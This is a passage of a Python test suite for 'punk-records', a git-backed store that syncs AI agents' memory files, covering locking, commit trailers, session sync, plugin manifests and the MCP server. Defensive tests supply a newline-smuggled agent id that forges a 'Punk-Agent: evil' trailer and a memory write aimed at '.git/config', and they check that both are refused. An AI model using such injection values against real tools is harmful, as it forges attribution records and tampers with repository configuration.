        text = (ROOT / "README.md").read_text(encoding="utf-8")
        relative = [t for t in re.findall(r"\]\(([^)\s]+)\)", text) if not t.startswith(("https://", "http://", "#"))]
        relative += re.findall(r"<img[^>]+src=[\"'](?!https?://)([^\"']+)", text)
        self.assertEqual(relative, [])


class TestStoreFormat(Base):
    """docs/store-format.md is a contract for tools that read a store without punk. These tests build
    a real store and check every fact the page states, so a format change has to update the page."""

    def setUp(self):
        super().setUp()
        self.doc = (ROOT / "docs" / "store-format.md").read_text(encoding="utf-8")
        self.store = Store(self.tmp / "store")
        self.store.init(machine="laptop")
        self.app = self.project("app", remote="git@github.com:Acme/Web.git")
        (self.app / "CLAUDE.md").write_text("- one\n")
        (self.app / ".claude" / "agents").mkdir(parents=True)
        (self.app / ".claude" / "agents" / "reviewer.md").write_text("review\n")
        self.linked = can_symlink()  # Windows without the privilege: the rest still runs
        if self.linked:
            os.symlink("CLAUDE.md", self.app / "AGENTS.md")
        self.sid = self.store.track(self.app)
        self.store.save()

    def tracked(self):
        r = subprocess.run(["git", "ls-files"], cwd=self.store.root, capture_output=True, text=True, check=True)
        return set(r.stdout.split())

    def test_branch_and_top_level_files(self):
        import re
        self.assertEqual(self.store.branch(), "main")
        files = self.tracked()
        for name in (".gitattributes", "README.md", "punk.json"):
            self.assertIn(name, files)
            self.assertRegex(self.doc, rf"(?m)^{re.escape(name)} ")  # in the layout block
        self.assertEqual(json.loads((self.store.root / "punk.json").read_text()), {"include": [], "exclude": []})
        self.assertNotIn(".git/punk-state.json", files)
        self.assertTrue((self.store.root / ".git" / "punk-state.json").exists())

    def test_ids_records_and_satellites(self):
        self.assertEqual(self.sid, "github.com/acme/web")
        files = self.tracked()
        self.assertIn("records/github.com/acme/web/CLAUDE.md", files)
        self.assertIn("records/github.com/acme/web/.claude/agents/reviewer.md", files)
        self.assertNotIn("records/github.com/acme/web/AGENTS.md", files)  # a link, recorded in links
        self.assertIn("records/global/.claude/CLAUDE.md", self.doc)
        self.assertEqual((self.store.root / "records" / self.sid / "CLAUDE.md").read_bytes(), b"- one\n")
        meta = json.loads((self.store.root / "satellites" / f"{self.sid}.json").read_text())
        expected = {"name": "app", "kind": "project", "remote": "git@github.com:Acme/Web.git"}
        if self.linked:
            expected["links"] = {"AGENTS.md": "CLAUDE.md"}
        self.assertEqual(meta, expected)
        for key in ("name", "kind", "remote", "links"):
            self.assertIn(f"`{key}`", self.doc)
        glob = json.loads((self.store.root / "satellites" / "global.json").read_text())
        self.assertEqual(glob, {"name": "global", "kind": "global"})
        bare = self.project("Some Tool!", remote="")
        subprocess.run(["git", "remote", "remove", "origin"], cwd=bare, capture_output=True)
        self.assertEqual(self.store.track(bare), "local/some-tool")

    def test_gitattributes_and_messages_are_documented(self):
        from punk_records import store as store_mod
        attrs = (self.store.root / ".gitattributes").read_text()
        self.assertEqual(attrs, store_mod.GITATTRIBUTES)
        for rule in ("* -text", "records/** merge=union"):
            self.assertIn(rule, attrs)
        self.assertIn("`* -text`", self.doc)
        self.assertIn("`merge=union`", self.doc)
        log = subprocess.run(["git", "log", "--format=%s"], cwd=self.store.root, capture_output=True, text=True,
                             check=True).stdout.splitlines()
        self.assertEqual(log[-1], "init punk records on laptop")
        self.assertIn(f"track {self.sid}", log)
        self.assertTrue(log[0].startswith("save "))
        for start in ("`init punk records on <machine>`", "`track <id>`", "`save ...`"):
            self.assertIn(start, self.doc)

    def test_encrypted_remote_names_match(self):
        from punk_records import crypt
        self.assertIn(f"`{crypt.BUNDLE}`", self.doc)
        self.assertEqual(crypt.REF, "refs/heads/main")
        self.assertIn("remote branch `main`", self.doc)


class TestStoreLock(Base):
    """Several punk processes (cron agents, hooks, the MCP server) can write one store at once."""

    def setUp(self):
        super().setUp()
        self.store = Store(self.tmp / "store")
        self.store.init(machine="host", track_global=False)
        app = self.project("app")
        (app / "CLAUDE.md").write_text("# App\n")
        self.sid = self.store.track(app)
        self.store.save()
        self.env = {**os.environ, "PYTHONPATH": str(ROOT / "src"), "PUNK_HOME": str(self.store.root)}

    def punk(self, *args, env=None):
        return subprocess.Popen([sys.executable, "-m", "punk_records", *args], env=env or self.env,
                                stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)

    def test_parallel_writers_keep_every_change(self):
        procs = [self.punk("remember", "-s", self.sid, f"lesson {i}") for i in range(8)]
        results = [(p.wait(timeout=120), p.communicate()[1]) for p in procs]
        self.assertEqual([code for code, _ in results], [0] * 8, results)
        text = self.store.read(self.sid, "CLAUDE.md")
        self.assertEqual(sorted(line for line in text.splitlines() if line.startswith("lesson")),
                         sorted(f"lesson {i}" for i in range(8)))
        fsck = subprocess.run(["git", "fsck", "--no-progress"], cwd=self.store.root, capture_output=True, text=True)
        self.assertEqual(fsck.returncode, 0, fsck.stderr)
        log = subprocess.run(["git", "log", "--format=%s"], cwd=self.store.root, capture_output=True, text=True,
                             check=True).stdout
        self.assertEqual(log.count(f"remember in {self.sid}/CLAUDE.md"), 8)

    def test_waits_then_gives_up_with_a_clear_error(self):
        with self.store.lock():
            p = self.punk("remember", "-s", self.sid, "late", env={**self.env, "PUNK_LOCK_TIMEOUT": "0.5"})
            code, err = p.wait(timeout=60), p.communicate()[1]
        self.assertNotEqual(code, 0)
        self.assertIn("another punk process is using the store", err)
        self.assertNotIn("late", self.store.read(self.sid, "CLAUDE.md"))

    def test_reentrant_in_one_process(self):
        os.environ["PUNK_LOCK_TIMEOUT"] = "2"  # a lock that is not re-entrant fails fast here
        with self.store.lock():
            self.store.sync()  # takes the lock again, and calls save inside
            self.store.append(self.sid, "CLAUDE.md", "inside")
        self.assertIn("inside", self.store.read(self.sid, "CLAUDE.md"))

    def test_a_crashed_holder_does_not_leave_it_locked(self):
        # keep a reference to the lock: a dropped one is garbage collected, which unlocks
        code = ("import os, sys; sys.path.insert(0, sys.argv[2]); from punk_records.store import Store; "
                "s = Store(sys.argv[1]); held = s.lock(); held.__enter__(); os._exit(0)")
        subprocess.run([sys.executable, "-c", code, str(self.store.root), str(ROOT / "src")], check=True, timeout=60)
        p = self.punk("remember", "-s", self.sid, "after crash", env={**self.env, "PUNK_LOCK_TIMEOUT": "2"})
        self.assertEqual(p.wait(timeout=60), 0, p.communicate()[1])

    def test_a_hook_reports_a_busy_store(self):
        from punk_records import hooks
        os.environ.pop("PUNK_LOCK_TIMEOUT", None)
        hooks.run(Store(self.tmp / "no-store"), "session-end", "{}")
        self.assertEqual(os.environ["PUNK_LOCK_TIMEOUT"], str(hooks.TIMEOUT - 10))  # shorter than the hook
        os.environ["PUNK_LOCK_TIMEOUT"] = "0.5"
        app = self.store.load_state()["paths"][self.sid]
        code = ("import sys, time; sys.path.insert(0, sys.argv[2]); from punk_records.store import Store; "
                "s = Store(sys.argv[1]); held = s.lock(); held.__enter__(); print('held', flush=True); time.sleep(30)")
        holder = subprocess.Popen([sys.executable, "-c", code, str(self.store.root), str(ROOT / "src")],
                                  stdout=subprocess.PIPE, text=True)
        try:
            self.assertEqual(holder.stdout.readline().strip(), "held")
            code, out, err = hooks.run(self.store, "session-end", json.dumps({"cwd": app}))
        finally:
            holder.kill()
            holder.communicate()
        self.assertEqual((code, out), (2, ""))
        self.assertIn("another punk process is using the store", err)

    def test_lock_file_is_never_committed(self):
        with self.store.lock():
            pass
        self.assertTrue((self.store.root / ".git" / "punk.lock").exists())
        files = subprocess.run(["git", "ls-files"], cwd=self.store.root, capture_output=True, text=True,
                               check=True).stdout.split()
        self.assertFalse([f for f in files if "punk.lock" in f])
        self.assertIn("`.git/punk.lock`", (ROOT / "docs" / "store-format.md").read_text(encoding="utf-8"))


class TestAgentTrailer(Base):
    """--agent / PUNK_AGENT record which agent made a change, as a git trailer a dashboard can read."""

    def setUp(self):
        super().setUp()
        self.store = Store(self.tmp / "store")
        self.store.init(machine="host", track_global=False)
        app = self.project("app")
        (app / "CLAUDE.md").write_text("# App\n")
        self.sid = self.store.track(app)
        self.store.save()
        os.environ["PUNK_HOME"] = str(self.store.root)
        os.environ.pop("PUNK_AGENT", None)

    def cli(self, *args):
        from io import StringIO
        from unittest import mock
        err = StringIO()
        with mock.patch("sys.stderr", err), mock.patch("sys.stdout", StringIO()):
            try:
                code = cli.main(list(args))
            except SystemExit as e:  # argparse errors
                code = e.code
        return code, err.getvalue()

    def agents(self, n=1):
        r = subprocess.run(["git", "log", f"-{n}", "--format=%(trailers:key=Punk-Agent,valueonly)%x00"],
                           cwd=self.store.root, capture_output=True, text=True, check=True)
        return [x.strip() for x in r.stdout.split("\0")[:n]]

    def test_agent_option_adds_a_trailer(self):
        self.assertEqual(self.cli("--agent", "acme/support", "remember", "-s", self.sid, "refunds need a ticket")[0], 0)
        self.assertEqual(self.agents(), ["acme/support"])
        subject = subprocess.run(["git", "log", "-1", "--format=%s"], cwd=self.store.root, capture_output=True,
                                 text=True, check=True).stdout.strip()
        self.assertEqual(subject, f"remember in {self.sid}/CLAUDE.md")

    def test_environment_variable_and_save_message(self):
        os.environ["PUNK_AGENT"] = "acme/implementer"
        (self.tmp / "app" / "CLAUDE.md").write_text("# App\n- run make test\n")
        self.assertEqual(self.cli("save", "-m", "implementer: run 06:00")[0], 0)
        self.assertEqual(self.agents(), ["acme/implementer"])
        body = subprocess.run(["git", "log", "-1", "--format=%B"], cwd=self.store.root, capture_output=True,
                              text=True, check=True).stdout
        self.assertEqual(body.strip(), "implementer: run 06:00\n\nPunk-Agent: acme/implementer")

    def test_no_agent_no_trailer(self):
        self.assertEqual(self.cli("remember", "-s", self.sid, "plain")[0], 0)
        self.assertEqual(self.agents(), [""])

    def test_invalid_ids_are_refused_before_anything_changes(self):
        head = self.store.git("rev-parse", "HEAD").stdout
        for bad in ("acme/support\nPunk-Agent: evil", "two words", "-flag", "x" * 129, "a\tb", ".hidden"):
            code, err = self.cli(f"--agent={bad}", "remember", "-s", self.sid, "nope")
            self.assertEqual(code, 2, bad)
            self.assertIn("invalid agent id", err, bad)
        self.assertEqual(self.store.git("rev-parse", "HEAD").stdout, head)
        self.assertNotIn("nope", self.store.read(self.sid, "CLAUDE.md"))
        self.assertEqual(Store(self.store.root, agent="").agent, None)  # empty means unset
        self.assertEqual(Store(self.store.root, agent="op/a.b@host:1+x").agent, "op/a.b@host:1+x")

    def test_git_passthrough_still_works_with_agent(self):
        # `--version` after `git` is git's, not punk's: the split must skip --agent like --home
        r = subprocess.run([sys.executable, "-m", "punk_records", "--agent", "acme/x", "git", "--version"],
                           env={**os.environ, "PYTHONPATH": str(ROOT / "src")}, capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue(r.stdout.startswith("git version"), r.stdout)

    def test_documented(self):
        doc = (ROOT / "docs" / "store-format.md").read_text(encoding="utf-8")
        self.assertIn("`Punk-Agent: <id>`", doc)
        self.assertIn("`PUNK_AGENT`", doc)


class TestSessionCommand(Base):
    """`punk session start|end`: the hooks' work for any agent runner, with exit codes it can act on."""

    def setUp(self):
        super().setUp()
        self.remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(self.remote), cwd=self.tmp)
        self.a = Store(self.tmp / "a-store")
        self.a.init(machine="a", track_global=False)
        git("remote", "add", "origin", str(self.remote), cwd=self.a.root)
        self.a_app = self.project("a/app")
        (self.a_app / "CLAUDE.md").write_text("- one\n")
        self.sid = self.a.track(self.a_app)
        self.a.sync()
        self.b = Store(self.tmp / "b-store")
        self.b.init(str(self.remote), machine="b", track_global=False)
        self.b_app = self.project("b/app")
        self.b.track(self.b_app)
        self.b.restore()

    def session(self, store, step, project, **env):
        r = subprocess.run([sys.executable, "-m", "punk_records", "--home", str(store.root), "session", step,
                            "--project", str(project)], capture_output=True, text=True,
                           env={**os.environ, "PYTHONPATH": str(ROOT / "src"), **env})
        return r.returncode, r.stdout, r.stderr

    def test_start_restores_and_end_saves_and_syncs(self):
        (self.b_app / "CLAUDE.md").write_text("- one\n- from b\n")
        self.b.sync()
        code, out, err = self.session(self.a, "start", self.a_app)
        self.assertEqual((code, err), (0, ""))
        self.assertEqual(out.strip(), f"punk: session start done for {self.sid}")
        self.assertEqual((self.a_app / "CLAUDE.md").read_text(), "- one\n- from b\n")
        (self.a_app / "CLAUDE.md").write_text("- one\n- from b\n- from a\n")
        code, _, err = self.session(self.a, "end", self.a_app)
        self.assertEqual((code, err), (0, ""))
        self.b.sync()
        self.assertEqual((self.b_app / "CLAUDE.md").read_text(), "- one\n- from b\n- from a\n")

    def test_end_with_an_agent_id_signs_the_commit(self):
        (self.a_app / "CLAUDE.md").write_text("- one\n- learned by an agent\n")
        r = subprocess.run([sys.executable, "-m", "punk_records", "--home", str(self.a.root), "--agent",
                            "acme/implementer", "session", "end", "--project", str(self.a_app)],
                           capture_output=True, text=True, env={**os.environ, "PYTHONPATH": str(ROOT / "src")})
        self.assertEqual(r.returncode, 0, r.stderr)
        agent = subprocess.run(["git", "log", "-1", "--format=%(trailers:key=Punk-Agent,valueonly)"],
                               cwd=self.a.root, capture_output=True, text=True, check=True).stdout.strip()
        self.assertEqual(agent, "acme/implementer")

    def test_an_unreachable_remote_is_a_warning(self):
        git("remote", "set-url", "origin", str(self.tmp / "gone.git"), cwd=self.a.root)
        code, _, err = self.session(self.a, "start", self.a_app)
        self.assertEqual(code, 0)
        self.assertIn("could not reach the remote", err)

    def separate_store(self, name):
        """A store made by its own `punk init`, later pointed at the shared remote (#51)."""
        c = Store(self.tmp / f"{name}-store")
        c.init(machine=name, track_global=False)
        git("remote", "add", "origin", str(self.remote), cwd=c.root)
        return c

    def test_init_continues_main_when_the_remote_head_names_another_branch(self):
        """A bare remote made with git's default branch (HEAD -> master) still gets punk's `main`:
        `punk init <url>` must continue that history, not start its own."""
        head = subprocess.run(["git", "--git-dir", str(self.remote), "symbolic-ref", "HEAD"],
                              capture_output=True, text=True).stdout.strip()
        if head == "refs/heads/main":  # this git's default branch is main; make the case happen
            subprocess.run(["git", "--git-dir", str(self.remote), "symbolic-ref", "HEAD", "refs/heads/master"],
                           check=True)
        c = Store(self.tmp / "c-store")
        c.init(str(self.remote), machine="c", track_global=False)
        remote_main = subprocess.run(["git", "--git-dir", str(self.remote), "rev-parse", "main"],
                                     capture_output=True, text=True, check=True).stdout.strip()
        self.assertEqual(c.git("rev-parse", "HEAD").stdout.strip(), remote_main)
        self.assertEqual(c.branch(), "main")
        self.assertTrue((c.root / "records" / self.sid / "CLAUDE.md").is_file())

    def test_import_joins_a_bundle_from_an_unrelated_store(self):
        """#64: `punk import` reaches the same join: a bundle from a store with another history keeps
        what only this store had and shows a differing memory as a conflict; a bundle that is not a
        punk store is refused and changes nothing."""
        (self.a_app / "AGENTS.md").write_text("- agents from a\n")
        self.a.save()
        bundle = self.tmp / "a.bundle"
        self.a.export_bundle(bundle)
        c = Store(self.tmp / "c-store")
        c.init(machine="c", track_global=False)
        c_app = self.project("c/web")
        (c_app / "CLAUDE.md").write_text("- from c\n")
        other = self.project("c/other", remote="git@github.com:me/other.git")
        (other / "CLAUDE.md").write_text("- other from c\n")
        c.track(c_app)
        other_id = c.track(other)
        c.save()
        before = c.git("rev-parse", "HEAD").stdout.strip()
        a_head = self.a.git("rev-parse", "HEAD").stdout.strip()
        acts = c.import_bundle(bundle)
        self.assertTrue(any("joined" in n for n in c.notices))
        joined = c.git("log", "-1", "--grep=^join", "--format=%P").stdout.split()
        self.assertEqual(joined, [a_head])  # linear: the join commit sits on the bundle's head
        self.assertIn(("conflict", "CLAUDE.md"), [(x.kind, x.rel) for x in acts])
        self.assertEqual((c_app / "CLAUDE.md").read_text(), "- from c\n")
        self.assertEqual((c_app / "AGENTS.md").read_text(), "- agents from a\n")
        self.assertTrue((c.records / other_id / "CLAUDE.md").is_file())
        backups = c.git("for-each-ref", "--format=%(objectname)", "refs/punk/before-join/").stdout.split()
        self.assertEqual(backups, [before])

        work = self.tmp / "not-a-store"
        work.mkdir()
        git("init", "-q", cwd=work)
        (work / "README.md").write_text("hello\n")
        git("add", "-A", cwd=work)
        git("commit", "-qm", "x", cwd=work)
        foreign = self.tmp / "foreign.bundle"
        git("bundle", "create", "-q", str(foreign), "HEAD", "--all", cwd=work)
        head = c.git("rev-parse", "HEAD").stdout
        with self.assertRaises(PunkError) as e:
            c.import_bundle(foreign)
        self.assertIn("not a punk store", str(e.exception))
        self.assertEqual(c.git("rev-parse", "HEAD").stdout, head)
        self.assertEqual(c.git("for-each-ref", "--format=%(objectname)", "refs/punk/before-join/").stdout.split(),
                         [before])  # no second backup for the refused bundle

    def test_a_store_started_separately_joins_the_remote(self):
        """#51: a store from its own `punk init` adopts the remote's history instead of never merging.
        What only one side has is kept; a file that differs is a conflict; nothing local is overwritten."""
        (self.a_app / "AGENTS.md").write_text("- agents from a\n")
        self.a.sync()
        c = self.separate_store("c")
        c_app = self.project("c/web")  # same git remote as a/app, another folder name
        (c_app / "CLAUDE.md").write_text("- from c\n")
        (c_app / ".claude").mkdir()
        (c_app / ".claude" / "napkin.md").write_text("- napkin from c\n")
        other = self.project("c/other", remote="git@github.com:me/other.git")
        (other / "CLAUDE.md").write_text("- other from c\n")
        c.track(c_app)
        other_id = c.track(other)
        c.save()
        before = c.git("rev-parse", "HEAD").stdout.strip()

        code, out, err = self.session(c, "start", c_app)
        self.assertEqual(code, 2, err)  # CLAUDE.md differs on the two sides
        self.assertIn("joined", err)
        self.assertIn(f"punk: conflict {self.sid}/CLAUDE.md (differs from the store copy", err)
        self.assertEqual((c_app / "CLAUDE.md").read_text(), "- from c\n")  # never overwritten
        self.assertEqual((c_app / "AGENTS.md").read_text(), "- agents from a\n")  # the remote's, restored
        backups = c.git("for-each-ref", "--format=%(objectname)", "refs/punk/before-join/").stdout.split()
        self.assertEqual(backups, [before])
        remote_head = subprocess.run(["git", "--git-dir", str(self.remote), "rev-parse", "main"],
                                     capture_output=True, text=True, check=True).stdout.strip()
        self.assertEqual(c.git("log", "-1", "--format=%P").stdout.split(), [remote_head])  # linear
        records = c.root / "records"
        self.assertEqual((records / self.sid / "CLAUDE.md").read_text(), "- one\n")  # the remote's copy
        joined = set(c.git("ls-tree", "-r", "--name-only", "HEAD").stdout.splitlines())
        for kept in (f"records/{self.sid}/.claude/napkin.md", f"records/{other_id}/CLAUDE.md",
                     f"satellites/{other_id}.json"):  # only this store had them: in the join commit
            self.assertIn(kept, joined)
        self.assertEqual(c.git("status", "--porcelain").stdout, "")
        self.assertEqual(json.loads((c.root / "satellites" / f"{self.sid}.json").read_text())["name"], "app")

        code, _, err = self.session(c, "end", c_app)
        self.assertEqual(code, 2, err)  # still the one conflict, and now shared
        self.assertNotIn("could not", err)
        code, _, err = self.session(self.a, "start", self.a_app)
        self.assertEqual(code, 0, err)
        self.assertEqual((self.a_app / ".claude" / "napkin.md").read_text(), "- napkin from c\n")
        self.assertEqual((self.a_app / "CLAUDE.md").read_text(), "- one\n")

        c.save([self.sid], force=True)  # c decides its CLAUDE.md wins
        code, _, err = self.session(c, "end", c_app)
        self.assertEqual(code, 0, err)
        code, _, err = self.session(self.a, "start", self.a_app)
        self.assertEqual((code, (self.a_app / "CLAUDE.md").read_text()), (0, "- from c\n"), err)

    def test_a_remote_that_is_not_a_punk_store_is_never_joined(self):
        other = self.tmp / "other.git"
        git("init", "-q", "--bare", str(other), cwd=self.tmp)
        work = self.tmp / "other-work"
        git("clone", "-q", str(other), str(work), cwd=self.tmp)
        (work / "notes.txt").write_text("not punk\n")
        git("add", "-A", cwd=work)
        git("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "x", cwd=work)
        git("push", "-q", "origin", "HEAD:main", cwd=work)
        git("remote", "set-url", "origin", str(other), cwd=self.a.root)
        head = self.a.git("rev-parse", "HEAD").stdout.strip()
        code, _, err = self.session(self.a, "start", self.a_app)
        self.assertEqual(code, 2, err)
        self.assertIn("is not a punk store", err)
        self.assertEqual(self.a.git("rev-parse", "HEAD").stdout.strip(), head)
        self.assertEqual(self.a.git("for-each-ref", "refs/punk/").stdout, "")

    def test_conflicting_store_changes_name_the_files(self):
        (self.b.root / "punk.json").write_text('{"include": ["from-b/*.md"]}\n')
        self.b.commit("b include")
        self.b.sync()
        (self.a.root / "punk.json").write_text('{"include": ["from-a/*.md"]}\n')
        self.a.commit("a include")
        code, _, err = self.session(self.a, "start", self.a_app)
        self.assertEqual(code, 2, err)
        self.assertIn("could not merge origin main: both changed punk.json", err)
        self.assertEqual(self.a.git("status", "--porcelain").stdout.strip(), "")  # left as it was

    def test_a_conflict_needs_a_person(self):
        (self.b_app / "CLAUDE.md").write_text("- one\n- from b\n")
        self.b.sync()
        (self.a_app / "CLAUDE.md").write_text("- one\n- edited on a too\n")
        code, out, err = self.session(self.a, "start", self.a_app)
        self.assertEqual(code, 2, err)
        self.assertIn(f"punk: conflict {self.sid}/CLAUDE.md", err)
        self.assertEqual(out, "")
        self.assertEqual((self.a_app / "CLAUDE.md").read_text(), "- one\n- edited on a too\n")  # never overwritten

    def test_no_store_or_untracked_project_fails(self):
        code, _, err = self.session(Store(self.tmp / "none"), "start", self.a_app)
        self.assertEqual(code, 1)
        self.assertIn("no store at", err)
        other = self.project("other", remote="git@github.com:me/other.git")
        code, _, err = self.session(self.a, "end", other)
        self.assertEqual(code, 1)
        self.assertIn("is not tracked", err)

    def test_a_busy_store_fails_without_waiting_forever(self):
        code = ("import sys, time; sys.path.insert(0, sys.argv[2]); from punk_records.store import Store; "
                "s = Store(sys.argv[1]); held = s.lock(); held.__enter__(); print('held', flush=True); "
                "time.sleep(30)")
        holder = subprocess.Popen([sys.executable, "-c", code, str(self.a.root), str(ROOT / "src")],
                                  stdout=subprocess.PIPE, text=True)
        try:
            self.assertEqual(holder.stdout.readline().strip(), "held")
            rc, _, err = self.session(self.a, "end", self.a_app, PUNK_LOCK_TIMEOUT="0.5")
        finally:
            holder.kill()
            holder.communicate()
        self.assertEqual(rc, 1)
        self.assertIn("another punk process is using the store", err)


    def test_usage_errors_fail_and_never_look_like_a_conflict(self):
        """2 means a person must act; a typo in the runner's command is "could not run"."""
        def punk(*args, **env):
            r = subprocess.run([sys.executable, "-m", "punk_records", "--home", str(self.a.root), *args],
                               capture_output=True, text=True,
                               env={**os.environ, "PYTHONPATH": str(ROOT / "src"), **env})
            return r.returncode, r.stderr

        project = ["--project", str(self.a_app)]
        for args, env, says in [
            (["--agent", "bad id!", "session", "start", *project], {}, "invalid agent id"),
            (["--agent=bad id!", "session", "end", *project], {}, "invalid agent id"),
            (["session", "start", *project], {"PUNK_AGENT": "bad id!"}, "invalid agent id"),
            (["session", "bogus", *project], {}, "invalid choice"),
            (["session", "start", "--bogus", *project], {}, "unrecognized arguments"),
            (["session", *project], {}, "required"),
        ]:
            with self.subTest(args=args, env=env):
                code, err = punk(*args, **env)
                self.assertEqual(code, 1)
                self.assertIn(says, err)
        # Other commands keep the usual exit code 2 for usage errors.
        self.assertEqual(punk("--agent", "bad id!", "status")[0], 2)
        self.assertEqual(punk("status", "--bogus")[0], 2)

class TestMCPRegistry(unittest.TestCase):
    """server.json lists punk in the MCP Registry; the registry rejects a version whose PyPI README
    lacks the matching `mcp-name:` line, and clients start it as `uvx punk-records mcp`."""

    def setUp(self):
        from punk_records import __version__
        self.version = __version__
        self.server = json.loads((ROOT / "server.json").read_text(encoding="utf-8"))

    def test_versions_follow_the_package(self):
        self.assertEqual(self.server["version"], self.version)
        self.assertEqual([p["version"] for p in self.server["packages"]], [self.version])

    def test_readme_proves_the_name(self):
        import re
        text = (ROOT / "README.md").read_text(encoding="utf-8")
        # the registry needs a boundary after the name: whitespace, a tag, or the comment close
        self.assertRegex(text, r"mcp-name: " + re.escape(self.server["name"]) + r"(\s|<|-->)")

    def test_pypi_package_starts_the_mcp_server(self):
        (pkg,) = self.server["packages"]
        self.assertEqual((pkg["registryType"], pkg["identifier"]), ("pypi", "punk-records"))
        self.assertEqual(pkg["packageArguments"], [{"type": "positional", "value": "mcp"}])
        self.assertLessEqual(len(self.server["description"]), 100)
        scripts = (ROOT / "pyproject.toml").read_text(encoding="utf-8").split("[project.scripts]")[1].split("\n[")[0]
        # uvx runs the executable named after the package
        self.assertRegex(scripts, r'(?m)^punk-records = "punk_records\.cli:main"$')
        self.assertRegex(scripts, r'(?m)^punk = "punk_records\.cli:main"$')


class TestClaudePlugin(unittest.TestCase):
    """claude-plugin/ is the Claude Code plugin, listed by .claude-plugin/marketplace.json. It must do
    what `punk install-hooks` and `claude mcp add ... punk mcp` do, and only name real commands."""

    def load(self, rel):
        return json.loads((ROOT / rel).read_text(encoding="utf-8"))

    def test_manifest_and_marketplace_agree(self):
        from punk_records import __version__
        plugin = self.load("claude-plugin/.claude-plugin/plugin.json")
        market = self.load(".claude-plugin/marketplace.json")
        self.assertEqual(plugin["version"], __version__)
        (entry,) = market["plugins"]
        self.assertEqual((entry["name"], entry["source"]), (plugin["name"], "./claude-plugin"))

    def test_hooks_match_install_hooks(self):
        from punk_records import hooks
        events = self.load("claude-plugin/hooks/hooks.json")["hooks"]
        self.assertEqual(set(events), set(hooks.EVENTS))
        for event, (matcher, action, status) in hooks.EVENTS.items():
            (group,) = events[event]
            self.assertEqual(group.get("matcher"), matcher)
            (h,) = group["hooks"]
            self.assertEqual(h, {"type": "command", "command": "punk", "args": ["hook", action],
                                 "timeout": hooks.TIMEOUT, "statusMessage": status})

    def test_mcp_server_runs_punk_mcp(self):
        servers = self.load("claude-plugin/.mcp.json")["mcpServers"]
        self.assertEqual(servers, {"punk-records": {"command": "punk", "args": ["mcp"]}})

    def test_setup_skill_names_real_commands(self):
        import re
        sub = next(a for a in cli.build_parser()._actions if isinstance(a.choices, dict))
        text = (ROOT / "claude-plugin" / "skills" / "setup" / "SKILL.md").read_text(encoding="utf-8")
        named = set(re.findall(r"`punk ([a-z][a-z-]*)", text))
        self.assertTrue(named)
        self.assertEqual(sorted(named - set(sub.choices)), [])


    def test_docs_install_with_real_claude_code_syntax(self):
        """Both install forms the README gives name this repo and the marketplace's real name."""
        market = self.load(".claude-plugin/marketplace.json")
        (entry,) = market["plugins"]
        readme = (ROOT / "README.md").read_text(encoding="utf-8")
        self.assertIn("/plugin marketplace add gablooge/punk-records", readme)
        self.assertIn(f"/plugin install {entry['name']}@{market['name']}", readme)
        self.assertIn(f"/plugin install {entry['name']} --marketplace gablooge/punk-records", readme)

    def test_readme_prompts_name_real_commands(self):
        """The copy-and-paste prompts in the README only name punk commands that exist."""
        import re
        sub = next(a for a in cli.build_parser()._actions if isinstance(a.choices, dict))
        readme = (ROOT / "README.md").read_text(encoding="utf-8")
        section = readme[readme.index("### Let your agent set it up"):readme.index("### Claude Code\n")]
        blocks = re.findall(r"```text\n(.*?)```", section, re.S)
        self.assertGreaterEqual(len(blocks), 8)
        named = set()
        for block in blocks:
            named |= set(re.findall(r"`punk (?:--agent \S+ )?([a-z][a-z-]*)", block.replace("\n", " ")))
        self.assertTrue({"init", "track", "session", "encrypt", "subscribe"} <= named)
        self.assertEqual(sorted(named - set(sub.choices)), [])

    def test_things_to_ask_block_matches_the_table(self):
        """The copyable block under "Things to ask your agent" holds exactly the table's phrases."""
        import re
        readme = (ROOT / "README.md").read_text(encoding="utf-8")
        section = readme[readme.index("### Things to ask your agent"):readme.index("### AI tools without MCP")]
        rows = re.findall(r'^\| "(.+?)" \|', section, re.M)
        (block,) = re.findall(r"```text\n(.*?)\n```", section, re.S)
        self.assertGreaterEqual(len(rows), 8)
        self.assertEqual(block.splitlines(), rows)

class TestMCP(Base):
    def test_tools(self):
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        p = self.project("app")
        (p / "CLAUDE.md").write_text("hello\n")
        sid = s.track(p)
        s.save()
        init = handle(s, {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
        self.assertEqual(init["result"]["serverInfo"]["name"], "punk-records")
        self.assertIsNone(handle(s, {"jsonrpc": "2.0", "method": "notifications/initialized"}))
        names = [t["name"] for t in handle(s, {"jsonrpc": "2.0", "id": 2, "method": "tools/list"})["result"]["tools"]]
        self.assertIn("append_memory", names)

        def call(name, **args):
            r = handle(s, {"jsonrpc": "2.0", "id": 3, "method": "tools/call",
                           "params": {"name": name, "arguments": args}})["result"]
            return r["content"][0]["text"], r["isError"]

        call("append_memory", satellite=sid, path="CLAUDE.md", text="- lesson learned")
        self.assertIn("lesson learned", (p / "CLAUDE.md").read_text())  # propagated locally
        text, err = call("search_memories", query="LESSON")
        self.assertFalse(err)
        self.assertIn("CLAUDE.md:2", text)
        _, err = call("append_memory", satellite=sid, path=".git/config", text="x")
        self.assertTrue(err)

    def test_stdio_server(self):
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        msgs = "\n".join(json.dumps(m) for m in [
            {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18"}},
            {"jsonrpc": "2.0", "method": "notifications/initialized"},
            {"jsonrpc": "2.0", "id": 2, "method": "tools/list"},
        ]) + "\n"
        out = subprocess.run([sys.executable, "-m", "punk_records", "--home", str(s.root), "mcp"],
                             input=msgs.encode(), capture_output=True,
                             env={**os.environ, "PYTHONPATH": str(ROOT / "src")}, check=True).stdout
        self.assertNotIn(b"\r", out)  # newline-delimited JSON, also on Windows
        replies = [json.loads(x) for x in out.decode("utf-8").splitlines()]
        self.assertEqual([r["id"] for r in replies], [1, 2])

    def test_stdio_server_is_utf8(self):
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        p = self.project("app")
        (p / "CLAUDE.md").write_text("caf\u00e9\n")
        sid = s.track(p)
        s.save()
        msgs = "\n".join(json.dumps(m, ensure_ascii=False) for m in [
            {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "append_memory", "arguments": {
